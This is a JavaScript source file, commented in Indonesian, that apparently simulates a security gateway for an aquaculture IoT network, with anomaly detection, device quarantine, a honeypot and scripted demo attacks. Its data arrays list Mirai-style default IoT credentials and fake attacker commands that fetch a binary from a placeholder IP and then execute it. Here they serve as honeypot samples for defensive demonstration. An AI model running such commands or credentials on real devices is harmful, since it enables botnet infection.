// =============================================================
// keamanan.js — Smart Security Gateway & Kesehatan Perangkat (PRD FR-08..12, §7, §9)
// Meniru modul keamanan di MPU Linux Arduino Uno Q:
//  • Device DNA & inventaris otomatis (FR-08): MAC, firmware, topik MQTT, pola paket, sidik jaringan
//  • Monitoring trafik per jendela 5 dtk + AI anomaly detection Isolation Forest (FR-09)
//  • Isolasi otomatis: ACL broker dicabut + VLAN karantina; perangkat asing diblokir (FR-10)
//  • Decoy/honeypot: Telnet 23, HTTP Admin 8080, MQTT tanpa TLS 1884 di 192.168.50.99 (FR-11)
//  • Fault detection sensor: NULL, EKSTREM, DATAR, LWT putus (FR-12)
//  • 7 simulasi serangan untuk demo pitching (berhenti sendiri)
// Semua acak memakai ctx.buatRng (deterministik per seed). Angka bertanda (asumsi) = asumsi simulasi.
// Urutan array: insiden[], fault[], decoy.tangkapan[], riwayatSerangan[] = TERBARU DI DEPAN;
// lalulintas.riwayat[] & perangkat[].riwayat[] = deret waktu (terlama di depan).
// =============================================================
import { JARINGAN, INTERVAL, KOMODITAS, DAFTAR_SKENARIO } from './konstanta.js';
import { gauss, batas, hashTeks, heksAcak, pilih } from './acak.js';
import { muatModel, skorIsolationForest, kontribusiJalur } from '../ai/isolationForest.js';
import { MODEL_ANOMALI } from '../ai/model/anomali.js';

// ---------- Patokan jaringan lokal ----------
const JENDELA = INTERVAL.JENDELA_KEAMANAN_DTK || 5;
const IP_GATEWAY = JARINGAN.IP_GATEWAY; // 192.168.50.1
const IP_DECOY = '192.168.50.99';
const IP_CLOUD = '198.51.100.10'; // (asumsi) contoh endpoint Web Digital Twin (Vercel/Railway), blok RFC 5737
const IP_NTP_HULU = '203.0.113.123'; // (asumsi) contoh NTP hulu, blok RFC 5737
const IP_DNS_HULU = '192.0.2.53'; // (asumsi) contoh DNS hulu, blok RFC 5737
/** Egress yang diizinkan HANYA untuk gateway (konektor aman cloud). Node kolam: default-deny ke internet. */
export const ALLOWLIST_EGRESS = [IP_CLOUD, IP_NTP_HULU, IP_DNS_HULU];
const PORT_BROKER = 8883; // (asumsi) Mosquitto lokal, MQTT over TLS
const PORT_DASHBOARD = 8000; // (asumsi) FastAPI + WebSocket dashboard lokal
const MAC_SIAR = 'ff:ff:ff:ff:ff:ff';
const IP_MDNS = '224.0.0.251';
export const VLAN = { produksi: 10, karantina: 99 }; // (asumsi)
const AMBANG_DNA = 0.6; // (asumsi) kecocokan Device DNA minimum per jendela
const AMBANG_AUTH = 5; // (asumsi) gagal autentikasi per jendela → brute force
const BOBOT_DNA = { mac: 0.1, firmware: 0.25, sidikJaringan: 0.2, topik: 0.2, pola: 0.15, protokol: 0.1 }; // (asumsi)
const JAM_PAKAN = KOMODITAS.vaname.pakan.jadwalJam;
const DEAUTH_SETELAH_DTK = 60; // (asumsi) perangkat asing diobservasi di sinkhole decoy sebelum deauth
const MAKS = { riwayatLalu: 720, riwayatPerangkat: 120, insiden: 100, fault: 200, tangkapan: 200, riwayatSerangan: 30, asing: 6 };
/** Fitur AI dihitung atas jendela geser 6 × 5 dtk = 30 dtk (mencakup tepat 1 siklus publish sensor node). (asumsi) */
const PANJANG_GESER = 6;
/** Masa tenggang AI setelah sesi baru / ganti mode (jendela geser belum terisi data mode baru); aturan tetap aktif. (asumsi) */
const TENGGANG_DTK = PANJANG_GESER * JENDELA;
/** Jenis perangkat yang dinilai Isolation Forest (perangkat IoT mesin-ke-mesin & perangkat tak dikenal). */
export const DINILAI_AI = new Set(['node-kolam', 'node-limbah', 'asing']);

// Profil perilaku (bagian "pola" Device DNA) per jenis & mode perangkat — rata-rata jangka panjang
// atas jendela geser 30 dtk (asumsi; dikalibrasi dari generator lalu lintas di bawah, lihat ml/latih_anomali.mjs).
const PROFIL = {
  gateway: {
    intervalDtk: 60, ukuranPaketB: 470, pps: 0.36, kbps: 1.35, port: [443, 123, 53],
    protokol: ['Broker MQTT/8883 (TLS)', 'HTTPS+WSS/443 → cloud', 'NTP/123', 'DNS/53', 'DHCP/67'],
  },
  'node-kolam': {
    intervalDtk: 30, ukuranPaketB: 113, pps: 0.5, kbps: 0.45, port: [PORT_BROKER, 123, 53],
    protokol: ['MQTT/8883 (TLS, QoS 1, LWT)', 'NTP/123 via gateway', 'DNS/53 via gateway'],
  },
  'node-limbah': {
    intervalDtk: 10, ukuranPaketB: 135, pps: 0.68, kbps: 0.73, port: [PORT_BROKER, 123, 53],
    protokol: ['MQTT/8883 (TLS, QoS 1, LWT)', 'NTP/123 via gateway', 'DNS/53 via gateway'],
  },
  klien: {
    intervalDtk: 1, ukuranPaketB: 390, pps: 1.75, kbps: 5.5, port: [PORT_DASHBOARD, 53],
    protokol: ['WebSocket/8000 (dashboard lokal)', 'HTTP REST/8000', 'DNS/53'],
  },
  asing: { intervalDtk: 0, ukuranPaketB: 150, pps: 0.6, kbps: 0.7, port: [], protokol: [] },
};
// Profil per mode operasi (dipilih _profilEfektif)
const PROFIL_MODE = {
  'gateway-flush': { intervalDtk: 60, ukuranPaketB: 1250, pps: 9, kbps: 95, port: [443] }, // kirim ulang antrean cloud
  'gateway-offline': { intervalDtk: 60, ukuranPaketB: 60, pps: 0.03, kbps: 0.015, port: [] }, // internet putus: hanya ARP/DHCP
  'node-limbah-proses': { intervalDtk: 5, ukuranPaketB: 135, pps: 1.3, kbps: 1.4, port: [PORT_BROKER, 123, 53] }, // telemetri waterflow 5 dtk
  'klien-idle': { intervalDtk: 25, ukuranPaketB: 62, pps: 0.09, kbps: 0.05, port: [PORT_DASHBOARD, 53] }, // layar mati: ping/pong WS
};

// Sidik jaringan pasif (DHCP option 55, TTL, sidik TLS) per kelas perangkat (asumsi ilustratif)
const SIDIK = {
  esp32: 'lwIP/ESP-IDF · DHCP55 1,3,28,6,15,44,46,47,31,33,121,43 · TTL 255',
  debian: 'Debian 12 · server DHCP/DNS lokal · TTL 64',
  android: 'Android 14 · DHCP55 1,3,6,15,26,28,51,58,59,43 · TTL 64',
  linux: 'Linux dhclient · DHCP55 1,28,2,3,15,6,119,12,44,47,26,121,42 · TTL 64',
};
const OUI_ESPRESSIF = ['24:6F:28', 'A4:CF:12', '3C:71:BF', '7C:9E:BD', 'C8:2B:96'];
const VENDOR_PENYERANG = [
  { oui: 'B8:27:EB', vendor: 'Raspberry Pi Foundation' },
  { oui: 'DC:A6:32', vendor: 'Raspberry Pi Trading' },
  { oui: '3C:A9:F4', vendor: 'Intel Corporate' },
  { oui: '50:C7:BF', vendor: 'TP-Link' },
];
const HOSTNAME_PENYERANG = ['kali', 'raspberrypi', 'DESKTOP-Q7M2K1', 'android-5f2c1e9a', 'scanner-01'];
// Kredensial bawaan perangkat IoT yang umum dicoba botnet (daftar publik gaya Mirai)
const KREDENSIAL_UMUM = ['root:xc3511', 'root:vizxv', 'admin:1234', 'root:888888', 'support:support', 'root:default',
  'admin:admin', 'user:user', 'root:12345', 'guest:guest', 'ubnt:ubnt', 'admin:password', 'root:root'];
const PERINTAH_PENYERANG = ['enable', 'system', 'shell', 'sh', '/bin/busybox TAMBAK', 'cat /proc/cpuinfo',
  'cd /tmp || cd /var/run', 'wget http://203.0.113.45/bins/x.mips -O .x', 'chmod 777 .x; ./.x tambak.telnet'];
const BANNER_DECOY = {
  23: 'BusyBox v1.22.1 telnetd — "tambak-ctrl login:"',
  8080: 'TAMBAK-CTRL Web Admin v2.3 (Basic Auth)',
  1884: 'Mosquitto 1.4.15 — anonim, tanpa TLS',
};

// ---------- Fitur AI anomali (urutan = urutan kolom model) ----------
const AMBANG_LAJU_LOG2 = 5; // (asumsi) aturan transparan laju paket: ≥ 32× profil normal

export const NAMA_FITUR_ANOMALI = [
  'log_pps_rel', 'log_kbps_rel', 'log_bpp_rel', 'log_port_unik', 'log_tujuan_unik',
  'log_gagal_auth', 'log_pelanggaran_acl', 'log_koneksi_luar', 'log_deviasi_interval',
];
export const LABEL_FITUR_ANOMALI = {
  log_pps_rel: 'Paket/detik relatif profil DNA (log₂)',
  log_kbps_rel: 'Kbps relatif profil DNA (log₂)',
  log_bpp_rel: 'Byte/paket relatif profil DNA (log₂)',
  log_port_unik: 'Port tujuan unik (log₂(1+n))',
  log_tujuan_unik: 'Alamat tujuan unik (log₂(1+n))',
  log_gagal_auth: 'Gagal autentikasi (log₂(1+n))',
  log_pelanggaran_acl: 'Pelanggaran ACL broker (log₂(1+n))',
  log_koneksi_luar: 'Koneksi ke IP publik (log₂(1+n))',
  log_deviasi_interval: 'Deviasi interval publish (log₂(1+dtk))',
};

// ---------- Katalog serangan simulasi ----------
const labelSkenario = (id, cadangan) => DAFTAR_SKENARIO.find((s) => s.id === id)?.label || cadangan;
/** target: 'global' (penyerang = perangkat asing baru) | 'node' (node ESP32 target; default kolam 2). */
export const JENIS_SERANGAN = {
  portScan: {
    id: 'portScan', label: labelSkenario('portScan', 'Pemindaian port'), target: 'global', durasiDtk: 150, jahatDariDtk: 10,
    fase: [
      { dari: 0, sampai: 10, nama: 'Perangkat asing bergabung ke Wi-Fi (DHCP/ARP)', jahat: false },
      { dari: 10, sampai: 130, nama: 'Pemindaian SYN port LAN + probe layanan', jahat: true },
      { dari: 130, sampai: 150, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  perangkatAsing: {
    id: 'perangkatAsing', label: labelSkenario('perangkatAsing', 'Perangkat asing (MAC kloning)'), target: 'node', durasiDtk: 120, jahatDariDtk: 0,
    fase: [
      { dari: 0, sampai: 5, nama: 'Asosiasi Wi-Fi memakai MAC kloning node', jahat: true },
      { dari: 5, sampai: 100, nama: 'Upaya MQTT CONNECT sebagai clientId node + probe SSH/HTTP', jahat: true },
      { dari: 100, sampai: 120, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  injeksiMqtt: {
    id: 'injeksiMqtt', label: labelSkenario('injeksiMqtt', 'Injeksi perintah MQTT'), target: 'node', durasiDtk: 120, jahatDariDtk: 0,
    fase: [
      { dari: 0, sampai: 5, nama: 'Sesi MQTT node diambil alih (kredensial bocor)', jahat: true },
      { dari: 5, sampai: 110, nama: 'Publish perintah ke topik cmd kolam lain + subscribe tambak/#', jahat: true },
      { dari: 110, sampai: 120, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  banjirDos: {
    id: 'banjirDos', label: labelSkenario('banjirDos', 'Banjir paket (DoS)'), target: 'node', durasiDtk: 120, jahatDariDtk: 0,
    fase: [
      { dari: 0, sampai: 5, nama: 'Lonjakan awal paket ke broker', jahat: true },
      { dari: 5, sampai: 100, nama: 'Banjir paket MQTT/TCP ke broker (ratusan–ribuan pps)', jahat: true },
      { dari: 100, sampai: 120, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  eksfiltrasi: {
    id: 'eksfiltrasi', label: labelSkenario('eksfiltrasi', 'Kebocoran data ke IP publik'), target: 'node', durasiDtk: 150, jahatDariDtk: 0,
    fase: [
      { dari: 0, sampai: 5, nama: 'Kueri DNS ke domain mencurigakan', jahat: true },
      { dari: 5, sampai: 140, nama: 'Koneksi keluar ke IP publik (diblokir firewall egress)', jahat: true },
      { dari: 140, sampai: 150, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  bruteForceDecoy: {
    id: 'bruteForceDecoy', label: labelSkenario('bruteForceDecoy', 'Brute-force ke decoy Telnet'), target: 'global', durasiDtk: 150, jahatDariDtk: 10,
    fase: [
      { dari: 0, sampai: 10, nama: 'Perangkat asing bergabung ke Wi-Fi (DHCP/ARP)', jahat: false },
      { dari: 10, sampai: 140, nama: 'Login berulang ke Telnet umpan 192.168.50.99:23', jahat: true },
      { dari: 140, sampai: 150, nama: 'Penyerang berhenti', jahat: false },
    ],
  },
  firmwareTidakSah: {
    id: 'firmwareTidakSah', label: labelSkenario('firmwareTidakSah', 'Firmware tidak sah (OTA)'), target: 'node', durasiDtk: 150, jahatDariDtk: 0,
    fase: [
      { dari: 0, sampai: 10, nama: 'Firmware tanpa tanda tangan ditanam (OTA) → node reboot', jahat: true },
      { dari: 10, sampai: 140, nama: 'Node tersambung dengan hash firmware baru + perilaku berubah', jahat: true },
      { dari: 140, sampai: 150, nama: 'Implan diam (firmware tetap terpasang sampai dipulihkan)', jahat: false },
    ],
  },
};
export const DAFTAR_JENIS_SERANGAN = Object.values(JENIS_SERANGAN);

/** Kategori insiden hasil klasifikasi bukti (prioritas kecil = lebih spesifik). */
export const KATEGORI_INSIDEN = {
  FIRMWARE_TIDAK_SAH: { label: 'Firmware tidak sah', prioritas: 1 },
  MAC_KLONING: { label: 'Perangkat asing (MAC kloning)', prioritas: 2 },
  EKSFILTRASI: { label: 'Upaya kebocoran data ke IP publik', prioritas: 3 },
  INJEKSI_MQTT: { label: 'Injeksi perintah MQTT (pelanggaran ACL)', prioritas: 4 },
  BRUTE_FORCE: { label: 'Brute-force kredensial', prioritas: 5 },
  PEMINDAIAN_PORT: { label: 'Pemindaian port', prioritas: 6 },
  BANJIR_DOS: { label: 'Banjir paket (DoS)', prioritas: 7 },
  SENTUH_DECOY: { label: 'Akses ke layanan umpan', prioritas: 8 },
  DNA_TIDAK_COCOK: { label: 'Device DNA tidak cocok', prioritas: 9 },
  ANOMALI_TRAFIK: { label: 'Anomali trafik (AI)', prioritas: 10 },
};
export const LABEL_LANGKAH = {
  TERDETEKSI: 'Terdeteksi', DIANALISIS: 'Dianalisis', ACL_DICABUT: 'ACL dicabut', VLAN_KARANTINA: 'VLAN karantina',
  FAILSAFE_LOKAL: 'Failsafe lokal kolam', DIPANTAU: 'Dipantau saja', NOTIFIKASI_ADMIN: 'Notifikasi admin',
  DEAUTH: 'Deauth Wi-Fi & daftar hitam', TERKENDALI: 'Aktivitas berhenti', AKTIF_KEMBALI: 'Aktivitas muncul lagi',
  VERIFIKASI_DNA: 'Verifikasi ulang DNA', ACL_DIPULIHKAN: 'ACL dipulihkan', DIPULIHKAN: 'Dipulihkan',
};

// ---------- Fault detection (FR-12) ----------
export const INFO_SENSOR = {
  ph: { label: 'pH (pH-4502C via ADS1115)', pendek: 'pH', satuan: '', rentang: [0, 14] },
  tds: { label: 'TDS (probe analog + MOSFET Sequential Reading)', pendek: 'TDS', satuan: 'ppm', rentang: [0, 3000] },
  suhu: { label: 'Suhu (DS18B20 1-Wire)', pendek: 'suhu', satuan: '°C', rentang: [0, 45] },
  do: { label: 'DO (probe galvanik via ADS1115)', pendek: 'DO', satuan: 'mg/L', rentang: [0, 20] },
  level: { label: 'Level air (JSN-SR04T)', pendek: 'level air', satuan: 'cm', rentang: null },
  node: { label: 'Node ESP32 (MQTT LWT)', pendek: 'node', satuan: '', rentang: null },
};
export const LABEL_JENIS_FAULT = {
  NULL: 'nilai null', EKSTREM: 'di luar rentang fisik', DATAR: 'sinyal datar ≥ 60 menit', LWT_PUTUS: 'node terputus (LWT)',
};
const SARAN_FAULT = {
  ph: {
    NULL: 'Periksa kabel BNC & modul pH-4502C/ADS1115 (I2C 0x48), lalu jalankan Guided Calibration pH.',
    EKSTREM: 'pH di luar 0–14: cek konektor probe & tegangan referensi ADS1115, lalu kalibrasi ulang 2/3-point (4,01/6,86/9,18).',
    DATAR: 'Bersihkan probe dari lumut/biofouling & jalankan Guided Calibration pH (buffer 4,01/6,86/9,18).',
  },
  tds: {
    NULL: 'Periksa MOSFET switch Sequential Reading & kabel probe TDS.',
    EKSTREM: 'TDS di luar 0–3.000 ppm: bersihkan elektroda, cek kompensasi suhu, kalibrasi dengan larutan 342/500 ppm.',
  },
  suhu: {
    NULL: 'Periksa resistor pull-up 4,7 kΩ & kabel 1-Wire DS18B20.',
    EKSTREM: 'Suhu di luar 0–45 °C (−127 °C = DS18B20 terputus): periksa konektor & kabel sensor.',
  },
  do: {
    NULL: 'Periksa kabel probe DO & koneksi ADS1115.',
    EKSTREM: 'DO di luar 0–20 mg/L: ganti elektrolit/membran probe & jalankan kalibrasi DO 1/2-point.',
  },
  level: {
    NULL: 'Periksa kabel trigger/echo JSN-SR04T.',
    EKSTREM: 'Level di luar rentang fisik: bersihkan transduser JSN-SR04T dari embun/kotoran & cek posisi pemasangan.',
  },
  node: {
    LWT_PUTUS: 'Periksa catu daya/adaptor, sinyal Wi-Fi & reset node. Pakan kolam terkunci failsafe lokal sampai node kembali.',
  },
};
const SENSOR_DIPERIKSA = ['ph', 'tds', 'suhu', 'do', 'level'];
const LABEL_JENIS_PERANGKAT = {
  gateway: 'Gateway keamanan', 'node-kolam': 'Node sensor kolam', 'node-limbah': 'Node unit limbah',
  klien: 'Klien dashboard', decoy: 'Umpan (decoy)', asing: 'Tidak terdaftar',
};

// ---------- Utilitas ----------
const pad = (n, w) => String(n).padStart(w, '0');
const r1 = (x) => Math.round(x * 10) / 10;
const r2 = (x) => Math.round(x * 100) / 100;
const r3 = (x) => Math.round(x * 1000) / 1000;
const r4 = (x) => Math.round(x * 10000) / 10000;
const aman = (x, d = 0) => (Number.isFinite(x) ? x : d);
const FORMAT = new Map();
/** Format angka id-ID (koma desimal, titik ribuan) untuk teks yang tampil ke pengguna. */
function fmt(x, d = 0) {
  let f = FORMAT.get(d);
  if (!f) {
    f = new Intl.NumberFormat('id-ID', { minimumFractionDigits: d, maximumFractionDigits: d });
    FORMAT.set(d, f);
  }
  return f.format(aman(x));
}
function poisson(rng, lambda) {
  if (!(lambda > 0)) return 0;
  if (lambda > 30) return Math.max(0, Math.round(lambda + Math.sqrt(lambda) * gauss(rng)));
  const L = Math.exp(-lambda);
  let k = 0;
  let p = 1;
  do { k++; p *= rng(); } while (p > L);
  return k - 1;
}
const heks2 = (rng) => heksAcak(rng, 2).toUpperCase();
const macAcak = (rng, oui) => `${oui}:${heks2(rng)}:${heks2(rng)}:${heks2(rng)}`;
/** Sidik Device DNA 12 heksadesimal (gabungan dua FNV-1a 32-bit). */
function sidik12(teks) {
  const a = hashTeks(teks).toString(16).padStart(8, '0');
  const b = hashTeks(`${teks}#dna`).toString(16).padStart(8, '0').slice(0, 4);
  return a + b;
}
const ja3 = (kelas) => hashTeks(`ja3:${kelas}`).toString(16).padStart(8, '0');
function simpangan(arr) {
  if (!arr.length) return 0;
  let m = 0;
  for (const v of arr) m += v;
  m /= arr.length;
  let s = 0;
  for (const v of arr) s += (v - m) ** 2;
  return Math.sqrt(s / arr.length);
}
function pushBatas(arr, item, maks) {
  arr.push(item);
  if (arr.length > maks) arr.shift();
}
const dekatJamPakan = (jam) => JAM_PAKAN.some((h) => jam >= h && jam - h < 10 / 60);
function laluKosong() {
  return { pps: 0, kbps: 0, bytePerPaket: 0, paket: 0, byte: 0, portUnik: 0, tujuanUnik: 0, gagalAuth: 0,
    pelanggaranAcl: 0, koneksiLuar: 0, deviasiIntervalDtk: 0, diblokir: 0 };
}
function jendelaKosong() {
  return { paket: 0, byte: 0, portList: [], tujuanList: [], portEkstra: 0, tujuanEkstra: 0, opsMqtt: 0,
    acl: 0, aclContoh: null, luar: 0, luarContoh: [], gagalAuth: 0, decoy: 0, decoyLayanan: [],
    paketJahat: 0, ditolak: 0, diblokir: 0, jahat: false };
}
function kirim(w, paket, byte, port, tujuan) {
  if (!(paket > 0)) return;
  w.paket += paket;
  w.byte += Math.max(paket * 40, byte);
  if (port != null && !w.portList.includes(port)) w.portList.push(port);
  if (tujuan != null && !w.tujuanList.includes(tujuan)) w.tujuanList.push(tujuan);
}
function kirimJahat(w, paket, byte, port, tujuan) {
  kirim(w, paket, byte, port, tujuan);
  w.paketJahat += paket;
  w.jahat = true;
}
const FITUR_NOL = new Array(NAMA_FITUR_ANOMALI.length).fill(0);

// ---------- Model Isolation Forest (dikompilasi sekali per modul) ----------
let MODEL_TERKOMPILASI;
function modelTerkompilasi() {
  if (MODEL_TERKOMPILASI === undefined) {
    try { MODEL_TERKOMPILASI = muatModel(MODEL_ANOMALI); } catch { MODEL_TERKOMPILASI = null; }
  }
  return MODEL_TERKOMPILASI;
}
/** Metadata model untuk UI (tanpa pohon). */
export const INFO_MODEL_ANOMALI = (() => {
  if (!MODEL_ANOMALI) {
    return { nama: 'Isolation Forest (belum dilatih)', algoritma: 'Isolation Forest', nPohon: 0, ukuranSampel: 0,
      fitur: NAMA_FITUR_ANOMALI, ambangDisarankan: JARINGAN.AMBANG_ANOMALI, metrik: null, statistikFitur: null };
  }
  const { pohon, ...meta } = MODEL_ANOMALI;
  return meta;
})();

/**
 * ctx = { buatRng(label), waktu(), notif(obj), mqtt(topik, arah, payload, retain), log(level, teks, sumber), peristiwa(nama, data), sarankanKecepatan(nilai, alasan) }
 * Peristiwa ke engine lewat ctx.peristiwa:
 *   'ISOLASI_NODE' {perangkatId, kolamId|null, alasan, insidenId}
 *   'PULIH_NODE'   {perangkatId, kolamId|null}
 */
export class GerbangKeamanan {
  /**
   * @param {object} ctx konteks modul dari Simulator
   * @param {{kolamIds?:number[], adaUnitLimbah?:boolean, isolasiOtomatis?:boolean, ambangAnomali?:number,
   *          adaDo?:boolean|null, tanpaModel?:boolean, pengamat?:Function|null}} opsi
   *   adaDo: null = deteksi otomatis (DO dianggap terpasang bila pernah terbaca angka)
   *   tanpaModel/pengamat: hanya untuk skrip pelatihan ml/
   */
  constructor(ctx, opsi = {}) {
    this.ctx = ctx;
    this.rng = ctx.buatRng('keamanan');
    this.opsi = {
      kolamIds: [1, 2, 3, 4], adaUnitLimbah: true, isolasiOtomatis: true, ambangAnomali: JARINGAN.AMBANG_ANOMALI,
      adaDo: null, tanpaModel: false, pengamat: null, ...opsi,
    };
    if (!Array.isArray(this.opsi.kolamIds) || !this.opsi.kolamIds.length) this.opsi.kolamIds = [1];
    this.model = this.opsi.tanpaModel ? null : modelTerkompilasi();
    this.infoModel = INFO_MODEL_ANOMALI;

    /**
     * Inventaris perangkat (Device DNA, FR-08):
     * { id, nama, jenis:'gateway'|'node-kolam'|'node-limbah'|'klien'|'decoy'|'asing', jenisLabel, kolamId,
     *   ip, mac, vendor, hostname, firmware:{versi, hash, hashResmi, cocok}, mqttClientId, topikIzin:{pub[], sub[]},
     *   pola:{intervalDtk, ukuranPaketB, protokol[], ppsRata, kbpsRata},
     *   dna:{sidik, sidikTeramati, sidikJaringan, kecocokan 0..1 (EWMA), kecocokanJendela, komponen{mac,firmware,sidikJaringan,topik,pola,protokol}},
     *   status:'TERVERIFIKASI'|'BARU'|'MENCURIGAKAN'|'TERISOLASI'|'DIBLOKIR'|'OFFLINE'|'UMPAN', skorPercaya 0..100,
     *   skorAnomali 0..1, online, terakhirTerlihat, rssiDbm, terdaftar, vlan, aclAktif, karantina:null|{sejakT, insidenId, vlan, mode},
     *   lalu:{pps, kbps, bytePerPaket, paket, byte, portUnik, tujuanUnik, gagalAuth, pelanggaranAcl, koneksiLuar, deviasiIntervalDtk, diblokir},
     *   riwayat:[{t, skor, pps}] (±120 jendela), fitur:[9], alasan:[teks], insidenId, macKloning?, meniru?, tampilTerpisah? }
     */
    this.perangkat = [];
    /** Agregat lalu lintas tiap jendela 5 dtk. riwayat: [{t, pps, mbpsLan, anomaliMaks, diblokir}] (maks 720 = 1 jam) */
    this.lalulintas = { riwayat: [], ppsTotal: 0, mbpsLan: 0, kbpsLan: 0, paketDiblokir: 0, linkMbps: 65, utilisasiPersen: 0, jendela: 0 };
    /**
     * Insiden (terbaru di depan): { id, t, tTerakhir, jenis (KATEGORI_INSIDEN), label, perangkatId, perangkatNama, kolamId,
     *   ip, mac, skor, ambang, keyakinan, sumberDeteksi:'AI'|'ATURAN'|'AI+ATURAN', tindakan:'ISOLASI'|'BLOKIR'|'DIPANTAU',
     *   status:'AKTIF'|'DITANGANI'|'DIPULIHKAN', ringkas, detail, alasan[], bukti[], fitur[{fitur,label,nilai,z,teks,kontribusi}],
     *   kontribusi[{fitur,label,bobot}], langkah[{kode,label,t,offsetMs,detail}], seranganId, latensiDeteksiDtk,
     *   jumlahJendela, paketDiblokir }
     */
    this.insiden = [];
    /** Decoy/honeypot (FR-11) */
    this.decoy = {
      ip: IP_DECOY,
      layanan: JARINGAN.DECOY.map((d) => ({ ...d, ip: IP_DECOY, sentuhan: 0, terakhirT: null, banner: BANNER_DECOY[d.port] || '' })),
      /** [{id, t, ipSumber, macSumber, perangkatId, layanan, port, kredensial, perintah, insidenId, setelahBlokir, seranganId}] terbaru di depan */
      tangkapan: [],
      totalSentuhan: 0,
      penyerangUnik: [],
    };
    /** Fault detection (FR-12), terbaru di depan:
     * {id, kunci, t, tTerakhir, perangkatId, kolamId, sensor, labelSensor, jenis:'NULL'|'EKSTREM'|'DATAR'|'LWT_PUTUS',
     *  nilai, satuan, rentang, status:'AKTIF'|'PULIH', saran, tPulih, durasiDtk} */
    this.fault = [];
    /** Serangan simulasi yang SEDANG berjalan:
     * {id, jenis, label, targetId, kolamId, penyerangId, ipPenyerang, macPenyerang, mulaiT, jahatMulaiT, selesaiT, durasiDtk,
     *  fase, aktif, terdeteksiT, ditindakT, insidenId, latensiDeteksiDtk, hasil} */
    this.serangan = [];
    /** Serangan yang sudah selesai (terbaru di depan, maks 30) — bentuk sama dengan serangan[] */
    this.riwayatSerangan = [];

    // ---- state internal (tidak diekspos ke UI) ----
    this._st = new Map(); // id perangkat → state internal
    this._peta = new Map(); // id perangkat → objek publik
    this._stSerangan = new Map(); // id serangan → state internal serangan
    this._insidenMap = new Map();
    this._insidenAktif = new Set();
    this._faultMap = new Map(); // kunci → fault AKTIF
    this._faultBersih = new Map(); // kunci → jumlah evaluasi bersih berturut-turut
    this._doPernah = new Set();
    this._n = { insiden: 0, fault: 0, serangan: 0, tangkapan: 0, asing: 0 };
    this._akum = 0;
    this._decoyJendela = 0;
    this._bangunInventaris();
  }

  // =========================================================
  // Inventaris & Device DNA
  // =========================================================
  _bangunInventaris() {
    const r = this.ctx.buatRng('keamanan-inventaris');
    const fwNode = { versi: 'node-fw 2.1.0 (ESP-IDF 5.2)', hash: `sha256:${heksAcak(r, 12)}` };
    const fwLimbah = { versi: 'limbah-fw 1.3.2 (ESP-IDF 5.2)', hash: `sha256:${heksAcak(r, 12)}` };
    this._daftarkan({
      id: 'gateway-unoq', nama: 'Master Smart Security Gateway', jenis: 'gateway', kolamId: null, ip: IP_GATEWAY,
      mac: macAcak(r, 'A8:61:0A'), vendor: 'Arduino AG (Uno Q 4GB)', hostname: 'unoq-gateway',
      firmware: { versi: 'Debian 12 · gw-sec 1.4.2', hash: `sha256:${heksAcak(r, 12)}` }, mqttClientId: 'gateway-core',
      topikIzin: { pub: ['tambak/+/cmd', 'tambak/keamanan/#', 'tambak/gateway/#'], sub: ['tambak/#'] },
      sidikJaringan: `${SIDIK.debian} · JA3 ${ja3('debian')}`, rssiDbm: null,
    });
    for (const id of this.opsi.kolamIds) {
      this._daftarkan({
        id: `esp32-kolam${id}`, nama: `Node Kolam ${id}`, jenis: 'node-kolam', kolamId: id, ip: `192.168.50.${10 + id}`,
        mac: macAcak(r, pilih(r, OUI_ESPRESSIF)), vendor: 'Espressif Inc.', hostname: `esp32-kolam${id}`,
        firmware: { ...fwNode }, mqttClientId: `kolam${id}`,
        topikIzin: {
          pub: [`tambak/kolam${id}/sensor`, `tambak/kolam${id}/status`, `tambak/kolam${id}/event`],
          sub: [`tambak/kolam${id}/cmd`, `tambak/kolam${id}/config`],
        },
        sidikJaringan: `${SIDIK.esp32} · JA3 ${ja3('esp32')}`, rssiDbm: -58 - Math.round(8 * r()),
      });
    }
    if (this.opsi.adaUnitLimbah) {
      this._daftarkan({
        id: 'esp32-limbah', nama: 'Node Unit Limbah', jenis: 'node-limbah', kolamId: null, ip: '192.168.50.20',
        mac: macAcak(r, pilih(r, OUI_ESPRESSIF)), vendor: 'Espressif Inc.', hostname: 'esp32-limbah',
        firmware: { ...fwLimbah }, mqttClientId: 'limbah',
        topikIzin: { pub: ['tambak/limbah/flow', 'tambak/limbah/status', 'tambak/limbah/event'], sub: ['tambak/limbah/cmd'] },
        sidikJaringan: `${SIDIK.esp32} · JA3 ${ja3('esp32')}`, rssiDbm: -63 - Math.round(6 * r()),
      });
    }
    this._daftarkan({
      id: 'tablet-operator', nama: 'Tablet Operator (dashboard lokal)', jenis: 'klien', kolamId: null, ip: '192.168.50.30',
      mac: macAcak(r, '5C:0A:5B'), vendor: 'Samsung Electronics (asumsi OUI)', hostname: 'Galaxy-Tab-Operator',
      firmware: { versi: 'Android 14 · app dashboard 1.0', hash: `sha256:${heksAcak(r, 12)}` }, mqttClientId: 'ws-tablet-01',
      topikIzin: { pub: [], sub: ['tambak/+/sensor', 'tambak/+/status', 'tambak/keamanan/alert'] },
      sidikJaringan: `${SIDIK.android} · JA3 ${ja3('android')}`, rssiDbm: -52 - Math.round(6 * r()),
    });
    // Decoy: tampil seperti pengendali lawas yang rentan (umpan), ditandai jenis 'decoy'
    const pDecoy = {
      id: 'decoy-umpan', nama: 'Decoy / Honeypot (umpan)', jenis: 'decoy', jenisLabel: LABEL_JENIS_PERANGKAT.decoy, kolamId: null,
      ip: IP_DECOY, mac: macAcak(r, 'C8:2B:96'), vendor: 'Espressif (identitas tiruan)', hostname: 'tambak-ctrl-legacy',
      firmware: { versi: 'umpan BusyBox 1.22 (tiruan)', hash: null, hashResmi: null, cocok: true },
      mqttClientId: null, topikIzin: { pub: [], sub: [] },
      pola: { intervalDtk: 0, ukuranPaketB: 0, protokol: JARINGAN.DECOY.map((d) => `${d.nama}/${d.port}`), ppsRata: 0, kbpsRata: 0 },
      dna: { sidik: null, sidikTeramati: null, sidikJaringan: null, kecocokan: 1, kecocokanJendela: 1, komponen: null },
      status: 'UMPAN', skorPercaya: 100, skorAnomali: 0, online: true, terakhirTerlihat: null, rssiDbm: null,
      terdaftar: true, vlan: VLAN.karantina, aclAktif: true, karantina: null, lalu: laluKosong(), riwayat: [], fitur: null,
      alasan: [], insidenId: null, tampilTerpisah: true,
    };
    this.perangkat.push(pDecoy);
